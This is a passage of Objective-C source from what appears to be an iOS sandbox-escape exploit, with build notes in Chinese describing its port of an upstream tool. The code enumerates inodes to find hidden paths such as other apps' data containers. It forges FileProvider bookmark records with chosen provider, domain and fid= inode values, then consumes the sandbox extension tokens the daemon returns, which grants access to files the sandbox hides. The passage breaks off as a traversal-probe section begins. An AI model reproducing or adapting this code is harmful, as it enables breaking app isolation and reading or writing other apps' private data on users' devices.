    dispatch_once(&once, ^{ lock = [NSLock new]; });
    return lock;
}

static NSArray<NSDictionary *> *SweepSnapshot(void) {
    NSLock *lock = SweepLock();
    [lock lock];
    NSArray<NSDictionary *> *snapshot = gSweep;
    [lock unlock];
    return snapshot;
}

NSDictionary *hd_inode_sweep(unsigned long long maxInodes, double seconds) {
    struct statfs sfs;
    if (statfs("/private/var/mobile", &sfs) != 0)
        return @{ @"tried": @0, @"resolved": @0, @"hidden": @0, @"elapsed": @0,
                  @"categories": @[], @"paths": @[] };
    fsid_t fsid = sfs.f_fsid;
    NSString *ourContainer = [[[NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES) firstObject]
        stringByDeletingLastPathComponent] copy];

    NSMutableArray<NSDictionary *> *paths = [NSMutableArray array];
    NSDate *t0 = [NSDate date];
    unsigned long long tried = 0, resolved = 0, hidden = 0;
    char buf[PATH_MAX];

    // name -> @[total, hidden, NSMutableArray samples]
    NSMutableDictionary *cats = [NSMutableDictionary dictionary];
    void (^bump)(NSString *, BOOL, NSString *) = ^(NSString *cat, BOOL isHidden, NSString *p) {
        NSMutableArray *c = cats[cat];
        if (!c) { c = [NSMutableArray arrayWithObjects:@0, @0, [NSMutableArray array], nil]; cats[cat] = c; }
        c[0] = @([c[0] unsignedLongLongValue] + 1);
        if (isHidden) {
            c[1] = @([c[1] unsignedLongLongValue] + 1);
            NSMutableArray *samples = c[2];
            if (samples.count < 8) [samples addObject:p];
        }
    };

    for (unsigned long long ino = 1; ino <= maxInodes; ino++) {
        if (-[t0 timeIntervalSinceNow] > seconds) break;
        tried++;
        if (FsGetPath(buf, sizeof(buf), fsid, ino) < 0) continue;
        resolved++;
        NSString *p = @(buf);
        if (!p) continue;
        struct stat st;
        BOOL accessible = (lstat(p.fileSystemRepresentation, &st) == 0);
        if (!accessible) hidden++;

        NSString *cat;
        if (ourContainer.length && [p hasPrefix:ourContainer]) {
            cat = @"our own container";
        } else if ([p hasPrefix:@"/private/var/mobile/Containers/Data/Application/"]) {
            cat = @"other apps' data containers";
        } else if ([p hasPrefix:@"/private/var/mobile/Containers/Shared/AppGroup/"]) {
            cat = @"app groups";
        } else if ([p hasPrefix:@"/private/var/mobile/Containers/Data/PluginKitPlugin/"]) {
            cat = @"app extensions";
        } else if ([p hasPrefix:@"/private/var/mobile/Library/"]) {
            cat = @"user Library";
        } else if ([p hasPrefix:@"/private/var/mobile/Media/"]) {
            cat = @"user Media";
        } else {
            cat = @"other";
        }
        bump(cat, !accessible, p);

        [paths addObject:@{ @"ino": @(ino), @"path": p, @"accessible": @(accessible) }];
    }

    NSMutableArray *catsOut = [NSMutableArray array];
    for (NSString *k in [cats.allKeys sortedArrayUsingComparator:^NSComparisonResult(NSString *a, NSString *b) {
        return [cats[b][0] compare:cats[a][0]];
    }]) {
        NSArray *c = cats[k];
        [catsOut addObject:@{ @"name": k, @"total": c[0], @"hidden": c[1], @"samples": c[2] }];
    }

    double el = -[t0 timeIntervalSinceNow];
    L(@"inode sweep: %llu tried, %llu resolved, %llu hidden, %.2fs", tried, resolved, hidden, el);
    for (NSDictionary *c in catsOut)
        L(@"   %-32s total %@  hidden %@", [c[@"name"] UTF8String], c[@"total"], c[@"hidden"]);

    NSArray<NSDictionary *> *completed = [paths copy];
    NSLock *lock = SweepLock();
    [lock lock];
    gSweep = completed;
    [lock unlock];

    return @{ @"tried": @(tried), @"resolved": @(resolved), @"hidden": @(hidden),
              @"elapsed": @(el), @"categories": catsOut, @"paths": completed };
}

/// A carrier bookmark plus the two identifier components we must reuse verbatim: the
/// prefix (ignored by the daemon but structurally required) and a REAL domain UUID.
///
/// ★ build262：载体不再依赖 iCloud Drive。
///
///   hotd0g 的原始做法是「拿一个真 bookmark，只换 provider 和 item」——载体是谁都行，
///   只要它里面有一条完整的 `fp:/<blob>/<provider>/<domain>/<item>` 记录。
///   上游拿 iCloud Drive 的 CloudDocs 当载体，但那条路在**没开 iCloud Drive 的设备上
///   必然拿不到**（真机实测 exists=0 → NSCocoaErrorDomain 260），于是 photos 穿越、
///   通用穿越、fid 三条通道全部死在同一个 `no carrier` 上 —— 这才是「第一步成功后
///   后面全不成功」里的一部分。
///   现在按顺序试：本 App 自己的容器（一定存在、一定有 fp 记录）→ 逐级父目录 →
///   Media → iCloud（仅当上面全失败时才轮到它）。
/// ★ build276：引导 Mobile Documents，逐行照抄 rooootdev/blobswap 的 carrier() 前半段。
///
/// blobswap 的真实顺序（blobswap/exploit/blob_swap.m · carrier）：
///   ① path   = /private/var/mobile/Library/Mobile Documents/com~apple~CloudDocs
///   ② parent = path 的父目录（= …/Mobile Documents）
///   ③ 对 parent 建 bookmark → resolveBookmarkData → 从 wrapper 取 scope → consume
///   ④ 有了这份扩展，再对 path 建 bookmark 才能读出完整的 0x2070 fp: 记录
///
/// Vellum 之前跳过了 ③ 与 ④ 的前半步：直接对 CloudDocs 建 bookmark，中间没有
/// 任何 consume。缺了引导扩展，daemon 会把后面的 resolveBookmarkData 静默丢弃 ——
/// 真机日志就是这个形态：连接 alive、launchd 放行，但每次 resolve 都 no reply。
///
/// 只在成功时缓存；失败留给 carrier 的 30 秒退避重试（用户中途打开 iCloud 也能自愈）。
static BOOL HDBootstrapMobileDocuments(void) {
    static BOOL succeeded = NO;
    static NSLock *bootLock; static dispatch_once_t once;
    dispatch_once(&once, ^{ bootLock = [NSLock new]; });
    [bootLock lock];
    if (succeeded) { [bootLock unlock]; return YES; }

    NSString *cloudDocs = @"/private/var/mobile/Library/Mobile Documents/com~apple~CloudDocs";
    NSString *parent = [cloudDocs stringByDeletingLastPathComponent];

    NSString *e = nil;
    NSData *bootstrap = BookmarkFor(parent, &e);
    if (!bootstrap.length) {
        L(@"bootstrap: %@ → bookmark FAIL — %@", parent, e ?: @"?");
        [bootLock unlock];
        return NO;
    }
    L(@"bootstrap: %@ → %lu B bookmark", parent, (unsigned long)bootstrap.length);

    if (!gProxy || !ConnAlive()) hd_connect();
    if (!gProxy) {
        L(@"bootstrap: 没有可用连接，跳过引导");
        [bootLock unlock];
        return NO;
    }

    NSString *url = nil, *err = nil; NSData *scope = nil;
    BOOL replied = ResolveOnceTimeout(bootstrap, &url, &scope, &err, 8.0);
    L(@"bootstrap: resolve -> %@ url=%@ scope=%luB err=%@",
      replied ? @"reply" : @"NO REPLY", url ?: @"nil",
      (unsigned long)scope.length, err ?: @"none");

    if (replied && scope.length) {
        int64_t h = ConsumeScope(scope);
        L(@"bootstrap: consumed scope handle=%lld（Mobile Documents 扩展已生效）", h);
        succeeded = (h > 0);
    }
    [bootLock unlock];
    return succeeded;
}

static NSArray<NSString *> *FPCarrierCandidates(void) {
    NSString *home = NSHomeDirectory() ?: @"";                       // …/Data/Application/<UUID>
    NSString *apps = [home stringByDeletingLastPathComponent];        // …/Data/Application
    NSString *data = [apps stringByDeletingLastPathComponent];        // …/Data
    NSMutableArray *c = [NSMutableArray array];
    // ★ build276：CloudDocs 排第一 —— blobswap 只认这一个载体
    //   （/private/var/mobile/Library/Mobile Documents/com~apple~CloudDocs）。
    //   Vellum 原来的顺序把 App 自己的 home 放前面，取到的是 LocalStorage 的 blob，
    //   和上游用的 CloudDocs blob 不是同一份。其余候选只当兜底，不再抢先。
    for (NSString *p in @[@"/private/var/mobile/Library/Mobile Documents/com~apple~CloudDocs",
                          @"/private/var/mobile/Library/Mobile Documents",
                          home, apps, data,
                          @"/private/var/mobile/Media/DCIM",
                          @"/private/var/mobile/Media/PhotoData",
                          @"/private/var/mobile/Media",
                          @"/private/var/mobile/Library"]) {
        if (p.length && ![c containsObject:p]) [c addObject:p];
    }
    return c;
}

// ★ build279：载体（carrier）状态提升为文件级，让 `hd_set_carrier` 能清缓存。
//
//   blobswap 的 `AppState` 里有一条硬性前提：进主界面前必须让用户从
//   「我的 iPhone」选一个文件夹，把它的 bookmark 交给 `bs_set_carrier`。
//   这不是可选项 —— 载体决定了伪造 item 的相对基准：
//     · 用户选的文件夹属于 LocalStorage 的**用户域**，`0x2070` 记录是
//       `fp:/<blob>/com.apple.FileProvider.LocalStorage/<domain>/<path>`，
//       上游的 `../../../../../Media` / `../../../../Data/...` 就是按这个域算的；
//     · App 自己的容器、iCloud 的 CloudDocs 是**别的 domain**，层数不一样，
//       照上游的穿越串走会落到不存在的路径上，daemon 只会静默丢弃。
//   真机日志里 `bootstrap ... NSCocoaErrorDomain 260` 说明 CloudDocs 那条根本
//   建不出 bookmark；继续拿 home 兜底，看起来"连接通了"，但每条穿越都失败。
static NSData *gUserCarrierBM = nil;     // 用户选的载体（security-scoped bookmark）
static NSData *gCarrierBM = nil;         // 已解析成功的载体缓存
static NSString *gCarrierBlob = nil;
static NSString *gCarrierDom = nil;
static NSTimeInterval gCarrierLastFail = 0;
static NSLock *gCarrierLock = nil;
static dispatch_once_t gCarrierOnce;

void hd_set_carrier(NSData *bm) {
    dispatch_once(&gCarrierOnce, ^{ gCarrierLock = [NSLock new]; });
    [gCarrierLock lock];
    gUserCarrierBM = [bm copy];
    // 换载体 = 之前的解析结果全部作废。
    gCarrierBM = nil;
    gCarrierBlob = nil;
    gCarrierDom = nil;
    gCarrierLastFail = 0;
    [gCarrierLock unlock];
    L(@"carrier: 用户载体已%@（%lu B）", bm.length ? @"设置" : @"清除", (unsigned long)bm.length);
}

static BOOL FPCarrier(NSData **outBM, NSString **outBlob, NSString **outDomain) {
    dispatch_once(&gCarrierOnce, ^{ gCarrierLock = [NSLock new]; });
    [gCarrierLock lock];
    // 上游用 dispatch_once 缓存结果，首次失败（iCloud Drive 还没挂上）就永久失败。
    // build255：改成"成功才缓存"，失败后 30 秒内不重复试（每次重试都是一次 XPC 往返）。
    if (!gCarrierBM && (gCarrierLastFail == 0 || [NSDate date].timeIntervalSince1970 - gCarrierLastFail > 30)) {
        // ① 用户选的载体优先 —— 与 blobswap 完全一致。
        NSData *userBM = gUserCarrierBM;
        if (userBM.length) {
            NSData *rec = BMRecordFor(userBM, 0x2070, NULL);
            NSString *fpid = rec ? [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding] : nil;
            NSArray *p = fpid ? [fpid componentsSeparatedByString:@"/"] : nil;
            if (p.count >= 4) {
                gCarrierBM = userBM; gCarrierBlob = p[1]; gCarrierDom = p[3];
                L(@"carrier: 用户载体 → %lu B · provider=%@ domain=%@",
                  (unsigned long)userBM.length, p.count > 2 ? p[2] : @"?",
                  gCarrierDom.length ? gCarrierDom : @"(空)");
                L(@"carrier: 用户载体 fpid=%@",
                  fpid.length > 220 ? [[fpid substringToIndex:220] stringByAppendingString:@"…"] : fpid);
            } else {
                L(@"carrier: 用户载体里没有 fp: 记录（fpid=%@）—— 请重新选「我的 iPhone」下的一个文件夹",
                  fpid ?: @"nil");
            }
        }

        // ② 没选载体（或选的不能用）才退回原来的自动探测。
        if (!gCarrierBM) {
            // ★ build276：照抄 blobswap —— 先做引导，再读载体。顺序不能反：
            //   没有 Mobile Documents 的扩展，CloudDocs 的 bookmark 读不出 fp: 记录。
            HDBootstrapMobileDocuments();

            NSString *tplPath = nil;
            for (NSString *cand in FPCarrierCandidates()) {
                NSString *e = nil;
                NSData *b = BookmarkFor(cand, &e);
                if (!b.length) {
                    L(@"carrier: %@ → bookmark FAIL — %@", cand, e ?: @"?");
                    continue;
                }
                if (!tplPath) tplPath = cand;
                NSData *rec = BMRecordFor(b, 0x2070, NULL);
                NSString *fpid = rec ? [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding] : nil;
                NSArray *p = fpid ? [fpid componentsSeparatedByString:@"/"] : nil;
                if (p.count >= 4) {
                    gCarrierBM = b; gCarrierBlob = p[1]; gCarrierDom = p[3];
                    L(@"carrier: %@ → %lu B · provider=%@ domain=%@", cand, (unsigned long)b.length,
                      p.count > 2 ? p[2] : @"?", gCarrierDom.length ? gCarrierDom : @"(空)");
                    L(@"carrier: fpid=%@", fpid.length > 220 ? [[fpid substringToIndex:220] stringByAppendingString:@"…"] : fpid);
                    break;
                }
                L(@"carrier: %@ → %lu B 但没有 fp: 记录（fpid=%@）", cand, (unsigned long)b.length, fpid ?: @"nil");
            }
            // ★ build276：删掉 build266 的「自造 blob」兜底。
            //
            //   那段是 Vellum 自己发明的，blobswap 没有。真机日志已经证明它只有坏处：
            //   假 blob 拼出来的 fpid 在 daemon 侧通不过，每一次 resolveBookmarkData
            //   都变成 no reply，还要白等 8 秒 —— 界面上的「一直打圈」就是它。
            //   上游的判据是硬的：拿不到真 fp: 记录就明确失败，不伪造。
            if (!gCarrierBM) {
                L(@"carrier: 没有可用的真 fp: 记录（用户载体=%@，引导=%@，模板=%@）—— 按上游直接判失败，不自造 blob",
                  gUserCarrierBM.length ? @"不可用" : @"未选",
                  HDBootstrapMobileDocuments() ? @"成功" : @"失败", tplPath ?: @"无");
                gCarrierLastFail = [NSDate date].timeIntervalSince1970;
            }
        }
    }
    NSData *cached = gCarrierBM; NSString *cachedBlob = gCarrierBlob, *cachedDom = gCarrierDom;
    [gCarrierLock unlock];
    if (!cached) return NO;
    if (outBM) *outBM = cached;
    if (outBlob) *outBlob = cachedBlob;
    if (outDomain) *outDomain = cachedDom;
    return YES;
}

#pragma mark - build281 · 自动载体（用户零操作）

/// 给一个目录当载体：建 bookmark，再确认它里面真的有 `0x2070` fp: 记录。
///
/// 为什么可以先拿 App 自己的 Documents 试：
///   「文件 › 我的 iPhone › Vellum」就是 `…/Containers/Data/Application/<UUID>/Documents`，
///   和 blobswap 弹窗让用户手选的那个文件夹在**同一层深度**上：
///     `../../../../`    → /private/var/mobile/Containers
///     `../../../../../` → /private/var/mobile
///   上游那两条穿越串正是按这个深度写死的。旧的自动探测取的是 `home`
///   （…/Application/<UUID>，比 Documents 浅一层），photos 穿越必然落到
///   不存在的路径 —— 这才是「连接通了、自检绿灯、导入还是失败」的真正原因。
///
/// 全程离线：bookmark 的 fp: 记录是本地 TOC 解析出来的，不花一次 XPC。
/// 失败就把原因交给上层，由 UI 弹窗让用户手选。
NSDictionary *hd_auto_carrier(NSString *dir) {
    if (!dir.length) return @{ @"ok": @NO, @"detail": @"目录为空" };
    BOOL isDir = NO;
    if (![[NSFileManager defaultManager] fileExistsAtPath:dir isDirectory:&isDir] || !isDir) {
        return @{ @"ok": @NO, @"detail": [NSString stringWithFormat:@"目录不存在：%@", dir] };
    }
    NSString *e = nil;
    NSData *bm = BookmarkFor(dir, &e);
    if (!bm.length) {
        return @{ @"ok": @NO,
                  @"detail": [NSString stringWithFormat:@"bookmark 建不出来（%@）", e ?: @"?"] };
    }
    NSData *rec = BMRecordFor(bm, 0x2070, NULL);
    NSString *fpid = rec ? [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding] : nil;
    NSArray *p = fpid ? [fpid componentsSeparatedByString:@"/"] : nil;
    if (p.count < 4) {
        L(@"auto-carrier: %@ → %lu B 但没有 fp: 记录（fpid=%@）",
          dir, (unsigned long)bm.length, fpid ?: @"nil");
        return @{ @"ok": @NO, @"bm": bm,
                  @"detail": @"这个目录没被文件 App 收录（拿不到 fp: 记录）" };
    }
    L(@"auto-carrier: %@ → %lu B · provider=%@ domain=%@", dir, (unsigned long)bm.length,
      p.count > 2 ? p[2] : @"?", p[3] ?: @"");
    return @{ @"ok": @YES, @"bm": bm, @"fpid": fpid ?: @"",
              @"provider": p.count > 2 ? p[2] : @"", @"domain": p[3] ?: @"",
              @"detail": @"ok" };
}

/// 当前载体能不能解析出 fp: 记录（界面 / 日志用）。
NSDictionary *hd_carrier_check(void) {
    if (!gProxy || !ConnAlive()) hd_connect();
    NSData *bm = nil; NSString *blob = nil, *dom = nil;
    BOOL ok = FPCarrier(&bm, &blob, &dom);
    return @{ @"ok": @(ok),
              @"blob": blob ?: @"",
              @"domain": dom ?: @"",
              @"bmBytes": @(bm.length),
              @"userCarrier": @(gUserCarrierBM.length > 0),
              @"detail": ok ? [NSString stringWithFormat:@"载体可用（domain=%@）", dom ?: @""]
                            : @"载体解析不出 fp: 记录" };
}


static NSDictionary *ProbeProviderDomainTimeout(NSString *prov, NSString *domOverride,
                                                NSString *item, NSTimeInterval timeout) {
    NSData *bm; NSString *blob, *dom;
    if (!FPCarrier(&bm, &blob, &dom))
        return @{ @"provider": prov, @"state": @"error", @"error": @"no carrier bookmark" };
    // nil means "reuse the carrier domain"; an empty string is a real empty
    // domain and must serialize as `provider//item`. The old length check made
    // every intended empty-domain probe silently reuse CloudDocs' UUID.
    if (domOverride != nil) dom = domOverride;
    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, prov, dom, item];
    NSString *er = nil;
    NSData *forged = RebuildWithKey(bm, 0x2070, [fpid dataUsingEncoding:NSUTF8StringEncoding],
                                    0x0101, NO, &er);
    if (!forged)
        return @{ @"provider": prov, @"state": @"error", @"error": er ?: @"rebuild failed" };
    NSString *u = nil, *err = nil; NSData *sc = nil;
    if (!ResolveOnceTimeout(forged, &u, &sc, &err, timeout)) {
        // -2001 no such provider; -2014 invalid provider; -1005 answered without item.
        // Timeouts and unrelated errors are not evidence that a provider is absent.
        BOOL registered = [err containsString:@"-1005"];
        BOOL absent = [err containsString:@"-2001"] || [err containsString:@"-2014"];
        NSString *state = registered ? @"registered" : absent ? @"absent" : @"error";
        return @{ @"provider": prov, @"state": state, @"error": err ?: @"?" };
    }
    ConsumeScope(sc);
    NSString *real = NormalizedPrivatePath(u);
    long entries = -1;
    DIR *d = opendir(real.fileSystemRepresentation);
    if (d) {
        entries = 0;
        struct dirent *e;
        while ((e = readdir(d))) {
            if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
            entries++;
        }
        closedir(d);
    }
    return @{ @"provider": prov, @"state": @"granted", @"path": real, @"url": u ?: @"",
              @"tokenClass": TokenClass(sc), @"tokenBytes": @(sc.length),
              @"writable": @(access(real.fileSystemRepresentation, W_OK) == 0),
              @"entries": @(entries), @"item": item };
}

static NSDictionary *ProbeProviderDomain(NSString *prov, NSString *domOverride, NSString *item) {
    return ProbeProviderDomainTimeout(prov, domOverride, item, 8);
}

#pragma mark - granting by inode, and the whole-volume browser

/// path -> inode, built from the sweep. fsgetpath names paths the sandbox hides, so this
/// map covers targets we cannot `stat` and therefore cannot bookmark by path at all.
static NSDictionary<NSString *, NSNumber *> *gInoOf = nil;

static NSDictionary<NSString *, NSNumber *> *BuildInoMap(void) {
    // Built exactly once from one completed sweep snapshot. dispatch_once blocks the
    // second caller until the immutable map is fully published.
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSArray<NSDictionary *> *paths = SweepSnapshot();
        if (!paths.count) paths = hd_inode_sweep(1200000, 10)[@"paths"];
        NSMutableDictionary *m = [NSMutableDictionary dictionary];
        for (NSDictionary *en in paths) {
            NSString *p = en[@"path"];
            if (!p) continue;
            m[p] = en[@"ino"];
            // fsgetpath reports /private/var/...; callers often hold the /var/... spelling.
            if ([p hasPrefix:@"/private"]) m[[p substringFromIndex:8]] = en[@"ino"];
            else m[[@"/private" stringByAppendingString:p]] = en[@"ino"];
        }
        gInoOf = [m copy];
        L(@"inode map: %lu paths", (unsigned long)gInoOf.count);
    });
    return gInoOf;
}

/// Grant a path through the LocalStorage provider's `fid=<inode>` item namespace rather
/// than through a path bookmark. Works on paths that cannot be stat'd, which is the whole
/// point: those cannot be bookmarked by path at all.
static unsigned long long ResolveInodeByWalk(NSString *path);

NSDictionary *hd_fid_grant(NSString *path) {
    if (!gProxy || !ConnAlive()) hd_connect();
    NSDictionary<NSString *, NSNumber *> *map = BuildInoMap();
    NSNumber *ino = map[path];
    if (!ino) {
        struct stat st;
        if (lstat(path.fileSystemRepresentation, &st) == 0) ino = @(st.st_ino);
    }
    if (!ino) {
        unsigned long long walked = ResolveInodeByWalk(path);
        if (walked) ino = @(walked);
    }
    if (!ino)
        return @{ @"ok": @NO, @"path": path, @"stage": @"no-inode",
                  @"detail": @"the sweep never named this path, so its inode is unknown" };
    NSDictionary *r = ProbeProviderDomain(@"com.apple.FileProvider.LocalStorage", @"",
                                          [NSString stringWithFormat:@"fid=%@", ino]);
    BOOL ok = [r[@"state"] isEqualToString:@"granted"];
    return @{ @"ok": @(ok), @"path": path, @"ino": ino,
              @"resolved": r[@"path"] ?: @"", @"tokenClass": r[@"tokenClass"] ?: @"none",
              @"tokenBytes": r[@"tokenBytes"] ?: @0, @"writable": r[@"writable"] ?: @NO,
              @"entries": r[@"entries"] ?: @(-1),
              @"stage": ok ? @"done" : @"refused", @"detail": r[@"error"] ?: @"" };
}

/// Grant one inode through the LocalStorage fid= namespace. On success the scope is
/// consumed inside ProbeProviderDomain, so the path is openable process-wide afterwards.
static NSDictionary *GrantFid(unsigned long long ino) {
    return ProbeProviderDomain(@"com.apple.FileProvider.LocalStorage", @"",
                               [NSString stringWithFormat:@"fid=%llu", ino]);
}

static unsigned long long ResolveInodeByWalk(NSString *path) {
    NSDictionary<NSString *, NSNumber *> *map = BuildInoMap();
    NSNumber *known = map[path];
    if (known) return known.unsignedLongLongValue;

    NSArray<NSString *> *comps = path.pathComponents;   // "/","private","var","mobile",...
    NSString *anchor = nil; unsigned long long anchorIno = 0; NSUInteger anchorIdx = 0;

    // Deepest ancestor already in the sweep map.
    for (NSInteger i = (NSInteger)comps.count - 1; i >= 1; i--) {
        NSString *a = [NSString pathWithComponents:
                       [comps subarrayWithRange:NSMakeRange(0, (NSUInteger)i)]];
        NSNumber *n = map[a];
        if (n) { anchor = a; anchorIno = n.unsignedLongLongValue; anchorIdx = (NSUInteger)i; break; }
    }
    // Bootstrap from the Data-volume home if nothing above the leaf was swept.
    if (!anchor) {
        for (NSString *boot in @[@"/private/var/mobile", @"/private/var"]) {
            if (![path hasPrefix:boot]) continue;
            for (unsigned long long i = 1; i <= 512; i++) {
                NSDictionary *r = GrantFid(i);
                if ([r[@"state"] isEqualToString:@"granted"] && [r[@"path"] isEqualToString:boot]) {
                    anchor = boot; anchorIno = i; anchorIdx = boot.pathComponents.count; break;
                }
            }
            if (anchor) break;
        }
    }
    if (!anchor) return 0;

    unsigned long long curIno = anchorIno;
    NSString *curPath = anchor;
    for (NSUInteger i = anchorIdx; i < comps.count; i++) {
        NSString *want = comps[i];
        if (![GrantFid(curIno)[@"state"] isEqualToString:@"granted"]) return 0;
        DIR *d = opendir(curPath.fileSystemRepresentation);
        if (!d) return 0;
        unsigned long long next = 0;
        struct dirent *e;
        while ((e = readdir(d))) {
            if (!strcmp(e->d_name, want.fileSystemRepresentation)) { next = e->d_ino; break; }
        }
        closedir(d);
        if (!next) return 0;
        curIno = next;
        curPath = [curPath stringByAppendingPathComponent:want];
        // Deliberately not caching into gInoOf: after BuildInoMap publishes it, the map is
        // read concurrently by hd_fid_grant on other tasks, and writing it
        // here would be a mutation-during-read abort. Re-walking a shared parent is cheap.
    }
    return curIno;
}


#pragma mark - bookmark diagnostics

/// Helper: collect every TOC key and its record bytes from a bookmark.
static NSDictionary<NSNumber *, NSArray *> *BMAllKeys(NSData *bm) {
    NSMutableDictionary *out = [NSMutableDictionary dictionary];
    BOOL ok = YES;
    uint32_t hdr = BMRead32(bm, 12, &ok);
    if (!ok || hdr < 16 || hdr > bm.length) return out;
    uint32_t tocOff = BMRead32(bm, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next = BMRead32(bm, t + 12, &ok);
        uint32_t count = BMRead32(bm, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t key = BMRead32(bm, e, &ok);
            (void)BMRead32(bm, e + 4, &ok);
            if (!ok) break;
            uint32_t type = 0;
            NSData *rec = BMRecordFor(bm, key, &type);
            if (rec) out[@(key)] = @[@(type), rec];
        }
        tocOff = next;
    }
    return out;
}

#pragma mark - reply bookmark, wrapper, and error shape

static id ErrorValueDescription(id value) {
    if (!value) return [NSNull null];
    if ([value isKindOfClass:NSURL.class]) return [value path] ?: [value absoluteString];
    if ([value isKindOfClass:NSData.class])
        return [NSString stringWithFormat:@"<NSData %lu bytes>", (unsigned long)[value length]];
    if ([value isKindOfClass:NSString.class] || [value isKindOfClass:NSNumber.class]) return value;
    if ([value isKindOfClass:NSError.class])
        return [NSString stringWithFormat:@"NSError %@ %ld", [value domain], (long)[value code]];
    NSString *description = [[value description] ?: @"<nil>" copy];
    return description.length <= 1000 ? description : [description substringToIndex:1000];
}

static NSArray<NSDictionary *> *ErrorChain(NSError *error) {
    NSMutableArray<NSDictionary *> *chain = [NSMutableArray array];
    NSError *current = error;
    for (NSUInteger depth = 0; current && depth < 8; depth++) {
        NSMutableDictionary *info = [NSMutableDictionary dictionary];
        for (id key in current.userInfo) {
            id value = current.userInfo[key];
            info[[key description]] = [key isEqual:NSUnderlyingErrorKey]
                ? ErrorValueDescription(value) : ErrorValueDescription(value);
        }
        [chain addObject:@{
            @"domain": current.domain,
            @"code": @(current.code),
            @"userInfo": info,
        }];
        current = current.userInfo[NSUnderlyingErrorKey];
        if (![current isKindOfClass:NSError.class]) break;
    }
    return chain;
}

static NSArray<NSString *> *BookmarkKeySummary(NSData *bm) {
    NSDictionary<NSNumber *, NSArray *> *keys = BMAllKeys(bm);
    NSMutableArray<NSString *> *out = [NSMutableArray array];
    for (NSNumber *key in [keys.allKeys sortedArrayUsingSelector:@selector(compare:)]) {
        NSArray *record = keys[key];
        [out addObject:[NSString stringWithFormat:@"0x%04x/0x%04x/%lu",
            key.unsignedIntValue, [record[0] unsignedIntValue],
            (unsigned long)[record[1] length]]];
    }
    return out;
}

static NSDictionary *ReplyShapeResolveWithReplyTimeout(NSData *bm, NSString *label, NSData **outReply,
                                                        NSTimeInterval timeout, BOOL releaseScopes) {
    if (!bm.length) return @{ @"label": label, @"state": @"no-bookmark" };
    __block id wrapper = nil;
    __block NSData *reply = nil;
    __block NSError *replyError = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [gProxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *b, NSError *e) {
        wrapper = w;
        reply = b;
        replyError = e;
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW,
            (int64_t)(timeout * NSEC_PER_SEC))) != 0)
        return @{ @"label": label, @"state": @"timeout" };

    NSData *scope = nil, *promiseScope = nil, *originalScope = nil;
    NSString *url = nil, *promiseURL = nil, *originalURL = nil;
    id originalWrapper = nil;
    @try {
        scope = [wrapper valueForKey:@"scope"];
        url = [[wrapper valueForKey:@"url"] path];
        promiseScope = [wrapper valueForKey:@"promiseScope"];
        promiseURL = [[wrapper valueForKey:@"promiseURL"] path];
        originalWrapper = [wrapper valueForKey:@"originalDocumentURLWrapper"];
        originalScope = [originalWrapper valueForKey:@"scope"];
        originalURL = [[originalWrapper valueForKey:@"url"] path];
    } @catch (NSException *ex) {
        return @{ @"label": label, @"state": @"kvc-error", @"error": ex.reason };
    }

    NSData *replyFPIDData = BMRecordFor(reply, 0x2070, NULL);
    NSString *replyFPID = replyFPIDData.length
        ? [[NSString alloc] initWithData:replyFPIDData encoding:NSUTF8StringEncoding] : nil;
    NSData *inputFPIDData = BMRecordFor(bm, 0x2070, NULL);
    NSString *inputFPID = inputFPIDData.length
        ? [[NSString alloc] initWithData:inputFPIDData encoding:NSUTF8StringEncoding] : nil;
    char magic[5] = {0};
    if (reply.length >= 4) [reply getBytes:magic range:NSMakeRange(0, 4)];

    NSMutableDictionary *row = [NSMutableDictionary dictionaryWithDictionary:@{
        @"label": label,
        @"state": wrapper ? @"wrapper" : @"refused",
        @"error": replyError.localizedDescription ?: @"",
        @"errorChain": ErrorChain(replyError),
        @"wrapperClass": wrapper ? NSStringFromClass([wrapper class]) : @"",
        @"url": NormalizedPrivatePath(url),
        @"tokenClass": TokenClass(scope),
        @"tokenBytes": @(scope.length),
        @"tokenPreview": TokenPreview(scope),
        @"promiseURL": NormalizedPrivatePath(promiseURL),
        @"promiseBytes": @(promiseScope.length),
        @"originalURL": NormalizedPrivatePath(originalURL),
        @"originalBytes": @(originalScope.length),
        @"inputBytes": @(bm.length),
        @"inputFPID": inputFPID ?: @"",
        @"inputKeys": BookmarkKeySummary(bm),
        @"replyBytes": @(reply.length),
        @"replyPresent": @(reply != nil),
        @"replyEqualsInput": @([reply isEqualToData:bm]),
        @"replyMagic": reply.length >= 4 ? @(magic) : @"",
        @"replyFPID": replyFPID ?: @"",
        @"replyRootFlagBytes": @(BMRecordFor(reply, 0x2030, NULL).length),
        @"replyNestedVolumeBytes": @(BMRecordFor(reply, 0x2040, NULL).length),
        @"replyKeys": BookmarkKeySummary(reply),
    }];
    if (outReply) *outReply = reply;
    int releaseErrors = 0;
    if (scope.length) {
        int64_t handle = ConsumeScope(scope);
        if (releaseScopes && handle >= 0) releaseErrors += sandbox_extension_release(handle) != 0;
    }
    if (promiseScope.length) {
        int64_t handle = ConsumeScope(promiseScope);
        if (releaseScopes && handle >= 0) releaseErrors += sandbox_extension_release(handle) != 0;
    }
    if (originalScope.length) {
        int64_t handle = ConsumeScope(originalScope);
        if (releaseScopes && handle >= 0) releaseErrors += sandbox_extension_release(handle) != 0;
    }
    if (releaseScopes) row[@"releaseErrorCount"] = @(releaseErrors);
    return row;
}

static NSDictionary *ReplyShapeResolveWithReply(NSData *bm, NSString *label, NSData **outReply) {
    return ReplyShapeResolveWithReplyTimeout(bm, label, outReply, 5, NO);
}

static NSDictionary *ReplyShapeResolve(NSData *bm, NSString *label) {
    return ReplyShapeResolveWithReply(bm, label, NULL);
}

#pragma mark - relative path traversal probes

static NSDictionary *TraversalResolve(NSData *carrier, NSString *blob, NSString *item, NSString *expectedPath) {
